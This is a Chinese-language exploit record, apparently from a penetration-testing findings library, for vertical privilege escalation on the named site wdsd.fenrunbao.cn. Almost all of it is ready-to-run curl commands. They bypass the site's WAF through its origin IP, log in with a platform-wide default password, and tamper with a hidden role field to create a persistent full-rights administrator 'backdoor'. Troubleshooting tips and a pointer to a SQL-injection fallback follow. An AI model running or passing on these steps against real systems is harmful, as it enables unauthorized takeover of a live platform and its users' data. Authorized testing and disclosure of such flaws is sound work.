# fenrunbao wdsd SystemGuanLiYuanAdd.aspx：role 隐藏域客户端可控 → 代理商自建 Role=10 系统管理员（垂直提权闭环）

## 原理
「系统管理员管理」新增页 /SystemGuanLiYuanAdd.aspx 的新账号角色完全由客户端隐藏域 `<input name="role" type="hidden" ...>` 决定，服务端保存事件（`ControlButton1$ButtonAdd`）只判登录、不判「当前会话角色是否有权创建管理员」：任意低权会话把 role 改成 10 提交，即可持久化创建一个全权系统管理员。叠加平台默认口令 888888（全账号可用，见同库 fenrunbao-wdsd-login-weak-password-username-oracle）与登录页无验证码/用户名 oracle，构成「外部人 → 默认口令代理商(Role=13) → 自建系统管理员(Role=10)」的完整控制链；且新建账号是**独立凭据**，不受既有账号改密/口令重置影响（对比读侧重置路线 id=578）。

角色语义（SystemRole.aspx 表实证）：10=系统管理员（home.aspx 全菜单）、13=代理商、11=「角色一」（可登录但 home.aspx 仅 4732B 无菜单）。

## 前置条件
1. 网络路径：站点前置阿里云 WAF，需直连源站绕过 —— `curl --noproxy '*' --resolve wdsd.fenrunbao.cn:443:47.99.166.9`（47.99.166.9 为源站 IP；走平台代理会被拦/TLS 握手失败）。
2. 一个任意角色的有效会话（实测用 Role=13 代理商 523/888888；默认口令全账号可用，登录名可经登录页 oracle 枚举）。
3. Cookie：`.ASPXAUTH`（登录后 Set-Cookie 下发，另有 `EmployeeId` 标识登录名）。

## 复现步骤（curl，逐步判据）
### 1) 默认口令登录取得 Role=13 会话
```bash
curl -sk --noproxy '*' --resolve wdsd.fenrunbao.cn:443:47.99.166.9 \
  -c jar523.txt https://wdsd.fenrunbao.cn/ -o login.html      # 取 __VIEWSTATE
VS=$(grep -o '__VIEWSTATE" value="[^"]*' login.html | sed 's/.*value="//;s/"$//')
curl -sk --noproxy '*' --resolve wdsd.fenrunbao.cn:443:47.99.166.9 \
  -b jar523.txt -c jar523.txt -X POST https://wdsd.fenrunbao.cn/ \
  --data-urlencode "__VIEWSTATE=$VS" \
  --data '__VIEWSTATEGENERATOR=C2EE9ABB&__EVENTTARGET=Submit1&Name=523&Pwd=888888&Submit1=%E7%A1%AE%E5%AE%9A' -i
```
判据：`HTTP/1.1 302 Found` + `Location: /home.aspx` + `Set-Cookie: EmployeeId=523` 与 `.ASPXAUTH=...`。

### 2) GET 新增页：确认角色来自客户端隐藏域
```bash
curl -sk --noproxy '*' --resolve wdsd.fenrunbao.cn:443:47.99.166.9 \
  -b jar523.txt https://wdsd.fenrunbao.cn/SystemGuanLiYuanAdd.aspx -o add.html
grep -o 'name="role"[^>]*value="[0-9]*"' add.html
VS2=$(grep -o '__VIEWSTATE" value="[^"]*' add.html | sed 's/.*value="//;s/"$//')
```
判据：HTTP 200（实测 12078B）——代理商 Role=13 会话能直接进「系统管理员新增页」本身就是越权信号；页内 `<input name="role" type="hidden" id="role" ... value="11" />`（新建默认 11，编辑既有账号时为其角色）= 角色由客户端决定。同构后台判据：角色字段是 hidden/radio 且无 disabled、服务端不二次校验。

### 3) 改 role=10 提交创建系统管理员
```bash
curl -sk --noproxy '*' --resolve wdsd.fenrunbao.cn:443:47.99.166.9 \
  -b jar523.txt -X POST https://wdsd.fenrunbao.cn/SystemGuanLiYuanAdd.aspx \
  --data-urlencode "__VIEWSTATE=$VS2" \
  --data '__VIEWSTATEGENERATOR=EC82B654&__EVENTTARGET=ControlButton1%24ButtonAdd&role=10&RealName=%E9%AA%8C%E8%AF%81%E6%B5%8B%E8%AF%952&LoginName=hxzztest02&Sex=%E7%94%B7&Telephone=13000000002&Mobile=13000000002&qq=&Email=&EmployeeId='
```
判据：HTTP 200（实测 12769B）+ `<script>alert('保存成功！！')</script>`。注意：`__EVENTTARGET` 必须是 `ControlButton1$ButtonAdd`（`$` 编码为 `%24`）；新增页 `__VIEWSTATEGENERATOR=EC82B654`，登录页是 `C2EE9ABB`，不要混用。

### 4) 列表确认新账号已落库
```bash
curl -sk --noproxy '*' --resolve wdsd.fenrunbao.cn:443:47.99.166.9 \
  -b jar523.txt 'https://wdsd.fenrunbao.cn/SystemGuanLiYuan.aspx?CheckType=CheckBox' -o list.html
```
判据：HTTP 200（实测 29605B），系统管理员列表出现新账号行（快照见「186 | hxzztest01 | 验证测试 | 男 | 13000000001 | 正常」；hxzztest01/hxzztest02 两条对照账号均实测可建）。

### 5) 新账号默认口令 888888 登录
同第 1 步登录流程，body 换成 `Name=hxzztest02&Pwd=888888`（新账号沿用平台默认口令）。
判据：`302 Found Location: /home.aspx` + `Set-Cookie: EmployeeId=hxzztest02`。

### 6) 确认全权管理员菜单（闭环）
```bash
curl -sk --noproxy '*' --resolve wdsd.fenrunbao.cn:443:47.99.166.9 \
  -b jar_hx.txt https://wdsd.fenrunbao.cn/home.aspx -o home10.html
grep -o "ShowShow('[^']*')\|ShowMain('[^']*')" home10.html
```
判据：HTTP 200（实测 18529B），含 `ShowShow('SystemGuanLiYuanAdd.aspx')`、`ShowMain('SystemMainMenu.aspx?CheckType=CheckBox')`、`ShowMain('SystemRole.aspx?CheckType=CheckBox')`、`ShowMain('SystemEmployee.aspx?MainMenuId=5')` 等系统管理菜单。对照：role=11 账号也能创建并登录，但其 home.aspx 仅 4732B、无任何管理菜单 —— 证明只有 role=10 才拿到全权。

### 7) 服务端持久化角色复核
```bash
curl -sk --noproxy '*' --resolve wdsd.fenrunbao.cn:443:47.99.166.9 \
  -b jar523.txt 'https://wdsd.fenrunbao.cn/SystemGuanLiYuanAdd.aspx?EmployeeId=hxzztest02'
```
判据：`<input name="role" ... value="10" />` + `<input name="LoginName" ... value="hxzztest02" disabled="disabled" />` —— 证明角色 10 已写入服务端，不是前端假象。

## 失败时的常见原因
- 走平台代理或漏 `--noproxy '*'`：阿里云 WAF 拦截 / TLS 握手失败 → 必须 `--noproxy '*'` + `--resolve` 直连源站。
- `__VIEWSTATE` 过期或跨会话复用 → 500（Viewstate MAC 校验，同库 webforms-client-seeded-captcha-bypass 已证篡改即 500）：同一 cookie jar 先 GET 取新值再 POST。
- `__EVENTTARGET` 写错（新增页是 `ControlButton1$ButtonAdd`，登录页是 `Submit1`）→ 服务端事件不触发，页面原样返回、无 alert。
- `__VIEWSTATEGENERATOR` 与页面不匹配（新增页 EC82B654 / 登录页 C2EE9ABB）→ 同上。
- LoginName 重复，或缺 RealName/Sex/Telephone/Mobile 等必填域 → 无 `alert('保存成功！！')`。
- 302 跳回登录页 = `.ASPXAUTH` 缺失/过期，重新登录。
- 平台已整改默认口令 → 第 1 步拿不到会话，整链失败；可改走同库 MSSQL 注入导管理员口令（fenrunbao-wdsdm-sapi-handler-ashx-dno2）。

## 与同库相邻条目的区别（为何单独立条）
- id=578（finding_id=94）：同一根因（System* 页只判登录不判角色）的**读侧越权** +「初始密码」把任意员工口令重置回 888888；本条是**写侧持久化后门**：直接创建全新 Role=10 管理员账号（自有凭据、全权菜单），不受既有账号改密/重置影响。
- id=561：弱口令入口本身（登录 oracle）；id=566：wdsdm 注入导管理员口令（无会话前置的替代路线）。

## 实测证据（task#14 finding_id=95，verified/confirmed）
2026-11-04 10:0x (+08)，macOS 工作机 `curl --noproxy '*' --resolve wdsd.fenrunbao.cn:443:47.99.166.9` 直连源站，Role=13 代理商会话（523/888888）实测步骤 1-7 全链通过（详见 verified_note 与留档 data/tasks/14/i2919：adm_add_post.html / adm_add_post_r10.html / adm_list.html / l10_post.hdr / home10.html / adm_detail_hx.html）。